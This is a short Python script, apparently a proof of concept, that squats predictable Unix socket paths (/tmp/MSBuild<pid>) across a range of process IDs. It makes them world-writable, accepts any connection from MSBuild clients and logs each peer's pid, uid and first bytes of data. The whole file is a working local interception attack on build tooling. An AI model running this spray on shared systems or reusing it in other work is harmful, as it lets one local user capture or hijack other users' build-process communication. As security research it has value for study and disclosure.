import os, socket, struct, sys, time

start = int(sys.argv[1]); count = int(sys.argv[2]); dur = float(sys.argv[3])
logpath = '/tmp/r34-spray.log'
log = open(logpath, 'a')
socks = {}
for pid in range(start, start + count):
    path = f"/tmp/MSBuild{pid}"
    try:
        s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
        s.bind(path)
        os.chmod(path, 0o666)
        s.listen(4)
        s.setblocking(False)
        socks[path] = s
    except OSError:
        pass
log.write(f"LISTENING {len(socks)} range={start}..{start+count-1}\n"); log.flush()
end = time.time() + dur
while time.time() < end:
    for path, s in socks.items():
        try:
            c, _ = s.accept()
            try:
                creds = c.getsockopt(socket.SOL_SOCKET, socket.SO_PEERCRED, 12)
                pid, uid, gid = struct.unpack('3i', creds)
            except Exception:
                pid = uid = gid = -1
            try:
                data = c.recv(128)
            except Exception:
                data = b''
            log.write(f"ACCEPTED {path} peer_pid={pid} peer_uid={uid} bytes={data.hex()}\n"); log.flush()
            c.close()
        except BlockingIOError:
            pass
        except Exception:
            pass
    time.sleep(0.001)
log.write("DONE\n"); log.close()
